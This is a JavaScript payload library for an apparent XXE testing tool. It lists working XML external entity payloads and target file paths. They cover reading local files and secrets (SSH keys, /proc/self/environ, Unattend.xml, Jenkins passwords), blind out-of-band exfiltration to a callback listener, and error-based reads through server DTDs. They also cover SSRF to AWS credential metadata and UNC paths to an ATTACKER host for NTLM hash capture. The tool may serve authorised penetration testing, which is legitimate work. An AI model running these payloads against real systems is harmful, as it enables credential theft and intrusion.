// XXE payload library for the XXE workbench. Each payload is an XML document template with
// placeholders resolved before the request is sent:
//   {{BODY}} — the view substitutes the loaded document's body (its root element and content),
//              with the chosen "injection element"'s text replaced by the payload's `inject` string.
//   ROOT     — the view substitutes the real root element name (DOCTYPE name must match it).
//   {{file}} — the view substitutes the target file URI you picked.
//   {{oob}}  — the backend substitutes a callback URL on Belchy's OOB listener (http://host:port).
//   {{dtd}}  — the backend substitutes the URL of the per-probe DTD the listener serves (`dtd`).
// `inject`   — what to place inside the chosen printed element (an entity reference, markup, …).
// `dtd`      — the external DTD served to the target for blind/error-based probes.
// `marker`   — a string to look for in the response/PDF that proves the probe worked.
// `oob`      — true when the payload needs the OOB listener on.

// Grouped so the dropdown is scannable. One-line files render fully in a narrow PDF cell;
// directory listings (Java file:// on a folder) are short and tell you the OS + real paths.
export const FILES = {
  linux: [
    { group: 'One-line files (render fully — try these first)', items: [
      ['file:///etc/hostname', 'hostname'],
      ['file:///etc/machine-id', 'machine id'],
      ['file:///proc/version', 'kernel version'],
      ['file:///proc/sys/kernel/hostname', 'hostname (proc)'],
      ['file:///proc/sys/kernel/osrelease', 'kernel release'],
      ['file:///etc/os-release', 'distro'],
      ['file:///etc/timezone', 'timezone'],
      ['file:///etc/debian_version', 'Debian version'],
      ['file:///etc/redhat-release', 'RHEL/CentOS version'],
      ['file:///proc/self/cmdline', 'process cmdline — Java classpath (NUL bytes)'],
      ['file:///proc/self/environ', 'process env — secrets/DB creds (NUL bytes)'],
      ['file:///proc/1/cgroup', 'container id (Docker/k8s)'],
    ] },
    { group: 'Directory listings (short — learn the OS & real paths)', items: [
      ['file:///', 'root /'],
      ['file:///etc/', '/etc'],
      ['file:///opt/', '/opt'],
      ['file:///tmp/', '/tmp'],
      ['file:///home/', '/home (user names)'],
      ['file:///root/', '/root'],
      ['file:///var/log/', '/var/log'],
      ['file:///proc/self/cwd/', 'app working directory'],
      ['file:///app/', '/app'],
      ['file:///usr/local/tomcat/', 'Tomcat home'],
    ] },
    { group: 'Multi-line (use a tall field / error-based)', items: [
      ['file:///etc/passwd', '/etc/passwd'],
      ['file:///etc/group', '/etc/group'],
      ['file:///etc/hosts', 'internal host names'],
      ['file:///etc/resolv.conf', 'DNS servers'],
      ['file:///etc/crontab', 'cron jobs'],
      ['file:///proc/net/tcp', 'open sockets (hex)'],
      ['file:///proc/net/fib_trie', 'internal IPs'],
    ] },
    { group: 'App config & secrets', items: [
      ['file:///proc/self/cwd/WEB-INF/web.xml', 'web.xml'],
      ['file:///proc/self/cwd/WEB-INF/classes/application.properties', 'Spring properties'],
      ['file:///proc/self/cwd/WEB-INF/classes/application.yml', 'Spring YAML'],
      ['file:///proc/self/cwd/WEB-INF/classes/hibernate.cfg.xml', 'Hibernate (DB creds)'],
      ['file:///usr/local/tomcat/conf/tomcat-users.xml', 'Tomcat users'],
      ['file:///root/.ssh/id_rsa', 'root SSH key'],
      ['file:///root/.bash_history', 'root shell history'],
      ['file:///var/lib/jenkins/secrets/initialAdminPassword', 'Jenkins admin pw'],
    ] },
    { group: 'Alternate schemes & SSRF (if file:/// is null)', items: [
      ['file:/etc/hostname', 'single-slash file:'],
      ['netdoc:/etc/passwd', 'netdoc: scheme (filter bypass)'],
      ['http://127.0.0.1:8080/', 'SSRF: local service'],
      ['http://169.254.169.254/latest/meta-data/', 'SSRF: cloud metadata (AWS)'],
      ['php://filter/convert.base64-encode/resource=/etc/passwd', 'PHP base64 filter'],
    ] },
  ],
  windows: [
    { group: 'System files (one-line-ish — try first)', items: [
      ['file:///C:/Windows/win.ini', 'win.ini'],
      ['file:///C:/Windows/system.ini', 'system.ini'],
      ['file:///C:/Windows/System32/drivers/etc/hosts', 'hosts'],
      ['file:///C:/Windows/System32/drivers/etc/networks', 'networks'],
      ['file:///C:/Windows/System32/drivers/etc/services', 'services'],
      ['file:///C:/Windows/WindowsUpdate.log', 'Windows Update log'],
      ['file:///C:/Windows/debug/NetSetup.log', 'NetSetup log'],
      ['file:///C:/Windows/setupact.log', 'setup log'],
    ] },
    { group: 'Directory listings (short — learn real paths)', items: [
      ['file:///C:/', 'C:\\'],
      ['file:///C:/Windows/', 'C:\\Windows'],
      ['file:///C:/Windows/Temp/', 'Temp'],
      ['file:///C:/Users/', 'Users (account names)'],
      ['file:///C:/Users/Public/', 'Public'],
      ['file:///C:/inetpub/wwwroot/', 'IIS web root'],
      ['file:///C:/Program%20Files/', 'Program Files'],
      ['file:///D:/', 'D:\\'],
    ] },
    { group: 'Config & credentials (XML → use CDATA read)', items: [
      ['file:///C:/inetpub/wwwroot/web.config', 'IIS web.config'],
      ['file:///C:/Windows/Microsoft.NET/Framework64/v4.0.30319/Config/web.config', '.NET machine config'],
      ['file:///C:/Windows/Panther/Unattend.xml', 'Unattend.xml (creds)'],
      ['file:///C:/Windows/System32/Sysprep/Unattend.xml', 'Sysprep Unattend.xml'],
      ['file:///C:/Program%20Files/Apache%20Software%20Foundation/Tomcat%209.0/conf/tomcat-users.xml', 'Tomcat users'],
      ['file:///C:/xampp/apache/conf/httpd.conf', 'XAMPP httpd.conf'],
      ['file:///C:/Users/Administrator/.ssh/id_rsa', 'Admin SSH key'],
    ] },
    { group: 'NTLM capture & alternate schemes', items: [
      ['file:////ATTACKER/share/x', 'UNC → NTLMv2 (run Responder)'],
      ['file://ATTACKER/share/x', 'UNC (alt form)'],
      ['file:/C:/Windows/win.ini', 'single-slash file:'],
      ['file:///c:/windows/win.ini', 'lowercase drive'],
      ['http://169.254.169.254/latest/meta-data/', 'SSRF: cloud metadata'],
    ] },
  ],
};

export const CATEGORIES = [
  {
    id: 'detect',
    name: 'Detection',
    hint: 'Safe probes to run first: does it process DTDs, resolve external entities, support XInclude?',
    payloads: [
      {
        id: 'internal', name: 'Internal entity (is the DTD processed?)',
        desc: 'If the marker appears in the output, the parser expands DTD entities — the surface is there.',
        xml: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE ROOT [\n  <!ENTITY xxe "BELCHYXXE7741">\n]>\n{{BODY}}',
        inject: '&xxe;', marker: 'BELCHYXXE7741',
      },
      {
        id: 'ext-general', name: 'External general entity → callback',
        desc: 'The parser fetches an external entity from the OOB listener. A hit proves XXE / SSRF.',
        xml: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE ROOT [\n  <!ENTITY xxe SYSTEM "{{oob}}/general">\n]>\n{{BODY}}',
        inject: '&xxe;', oob: true,
      },
      {
        id: 'ext-param', name: 'External parameter entity → callback',
        desc: 'Fires during DTD processing — works even when a content entity reference is not expanded.',
        xml: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE ROOT [\n  <!ENTITY % p SYSTEM "{{oob}}/param">\n  %p;\n]>\n{{BODY}}',
        oob: true,
      },
      {
        id: 'doctype-system', name: 'External DTD in DOCTYPE (no ENTITY keyword)',
        desc: 'Bypasses filters that look for "<!ENTITY". The parser fetches the external subset.',
        xml: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE ROOT SYSTEM "{{oob}}/doctype">\n{{BODY}}',
        oob: true,
      },
      {
        id: 'xinclude', name: 'XInclude (no DOCTYPE)',
        desc: 'Works when DOCTYPE is blocked but XInclude is on. Reads {{file}} into a printed element.',
        xml: '<?xml version="1.0" encoding="UTF-8"?>\n{{BODY}}',
        inject: '<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" parse="text" href="{{file}}"/>',
      },
    ],
  },
  {
    id: 'read',
    name: 'File read (in-band)',
    hint: 'The file comes back in the response / the generated PDF. Start with a one-line file.',
    payloads: [
      {
        id: 'file', name: 'Read a file into the document',
        desc: 'The classic. Pick the target file; the entity is placed in the chosen printed element.',
        xml: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE ROOT [\n  <!ENTITY xxe SYSTEM "{{file}}">\n]>\n{{BODY}}',
        inject: '&xxe;',
      },
      {
        id: 'cdata', name: 'Read an XML file (CDATA wrap)',
        desc: 'For files that contain < > & (web.config, Unattend.xml). Needs the OOB DTD.',
        xml: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE ROOT [\n  <!ENTITY % start "<![CDATA[">\n  <!ENTITY % file SYSTEM "{{file}}">\n  <!ENTITY % end "]]>">\n  <!ENTITY % dtd SYSTEM "{{dtd}}">\n  %dtd;\n]>\n{{BODY}}',
        inject: '&all;', dtd: '<!ENTITY all "%start;%file;%end;">', oob: true,
      },
    ],
  },
  {
    id: 'blind',
    name: 'Blind (out-of-band)',
    hint: 'Nothing is printed. The file is exfiltrated to, or named in an error fetched from, the OOB listener. Turn the listener on.',
    payloads: [
      {
        id: 'exfil', name: 'Exfiltrate a file over HTTP',
        desc: 'One-line files only (HTTP URLs reject newlines). The content arrives in the callback query string.',
        xml: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE ROOT [\n  <!ENTITY % dtd SYSTEM "{{dtd}}">\n  %dtd;\n]>\n{{BODY}}',
        dtd: '<!ENTITY % file SYSTEM "{{file}}">\n<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM \'{{oob}}/leak?x=%file;\'>">\n%eval;\n%exfil;',
        oob: true,
      },
      {
        id: 'error', name: 'Error-based exfiltration',
        desc: 'The file content appears inside a "file not found" parser error (shown in the response / SOAP fault).',
        xml: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE ROOT [\n  <!ENTITY % dtd SYSTEM "{{dtd}}">\n  %dtd;\n]>\n{{BODY}}',
        dtd: '<!ENTITY % file SYSTEM "{{file}}">\n<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM \'file:///nonexistent/%file;\'>">\n%eval;\n%error;',
        oob: true,
      },
    ],
  },
  {
    id: 'localdtd',
    name: 'Error-based (no outbound)',
    hint: 'When the server cannot reach you: reuse a DTD already on the server. The file appears in the error.',
    payloads: [
      {
        id: 'linux-fontconfig', name: 'Linux — fontconfig fonts.dtd',
        desc: 'Likely present on a server that renders PDFs (fonts installed).',
        xml: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE ROOT [\n  <!ENTITY % local_dtd SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd">\n  <!ENTITY % expr \'aaa)>\n    <!ENTITY &#x25; file SYSTEM "{{file}}">\n    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">\n    &#x25;eval;\n    &#x25;error;\n    <!ELEMENT aa (bb\'>\n  %local_dtd;\n]>\n{{BODY}}',
      },
      {
        id: 'windows-cim20', name: 'Windows — cim20.dtd',
        desc: 'Present on every Windows install.',
        xml: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE ROOT [\n  <!ENTITY % local_dtd SYSTEM "file:///C:/Windows/System32/wbem/xml/cim20.dtd">\n  <!ENTITY % SuperClass \'>\n    <!ENTITY &#x25; file SYSTEM "{{file}}">\n    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">\n    &#x25;eval;\n    &#x25;error;\n    <!ENTITY test "test"\'\n  >\n  %local_dtd;\n]>\n{{BODY}}',
      },
    ],
  },
  {
    id: 'ssrf',
    name: 'SSRF / NTLM',
    hint: 'Reach internal services and cloud metadata through the XML parser, or capture a Windows NTLM hash.',
    payloads: [
      {
        id: 'aws', name: 'AWS metadata (IMDSv1)',
        desc: 'The credentials endpoint. Edit the path for other metadata.',
        xml: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE ROOT [\n  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">\n]>\n{{BODY}}',
        inject: '&xxe;',
      },
      {
        id: 'internal', name: 'Internal service',
        desc: 'Change the URL to a host the parser can reach but you cannot.',
        xml: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE ROOT [\n  <!ENTITY xxe SYSTEM "http://127.0.0.1:8080/">\n]>\n{{BODY}}',
        inject: '&xxe;',
      },
      {
        id: 'unc', name: 'Windows UNC → NTLM capture',
        desc: 'Run Responder on your host (replace ATTACKER); the server sends its NTLMv2 hash.',
        xml: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE ROOT [\n  <!ENTITY xxe SYSTEM "file:////ATTACKER/share/x">\n]>\n{{BODY}}',
        inject: '&xxe;',
      },
    ],
  },
  {
    id: 'break',
    name: 'Break the generator',
    hint: 'Make generation throw: the stack trace, library name and file paths it leaks help you aim the next payload.',
    payloads: [
      { id: 'nul', name: 'Illegal XML character', desc: 'A NUL character in the content.', xml: '<?xml version="1.0" encoding="UTF-8"?>\n{{BODY}}', inject: 'A&#x0;B' },
      { id: 'surrogate', name: 'Lone surrogate', desc: 'Encoder / parser error.', xml: '<?xml version="1.0" encoding="UTF-8"?>\n{{BODY}}', inject: 'A&#xD800;B' },
      { id: 'notwf', name: 'Unescaped ampersand', desc: 'Not well-formed.', xml: '<?xml version="1.0" encoding="UTF-8"?>\n{{BODY}}', inject: 'A & B' },
      { id: 'expand', name: 'Bounded entity expansion', desc: 'Safe check that nested entities expand (≈1000 chars; NOT billion laughs).', xml: '<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE ROOT [\n  <!ENTITY a "XXXXXXXXXX">\n  <!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">\n  <!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;">\n]>\n{{BODY}}', inject: '&c;' },
      { id: 'markup', name: 'Markup injection (HTML-rendered PDF)', desc: 'If the PDF is built from HTML / FO by string concatenation, this becomes real markup.', xml: '<?xml version="1.0" encoding="UTF-8"?>\n{{BODY}}', inject: '&lt;b&gt;BOLD&lt;/b&gt;&lt;img src="{{oob}}/img"&gt;', oob: true },
      { id: 'template', name: 'Template injection probe', desc: 'Look for 49 in the output.', xml: '<?xml version="1.0" encoding="UTF-8"?>\n{{BODY}}', inject: '${7*7} #{7*7} &lt;%= 7*7 %&gt; @(7*7)' },
    ],
  },
];

export const BY_ID = Object.fromEntries(CATEGORIES.flatMap((c) => c.payloads.map((p) => [`${c.id}:${p.id}`, { ...p, cat: c.id }])));
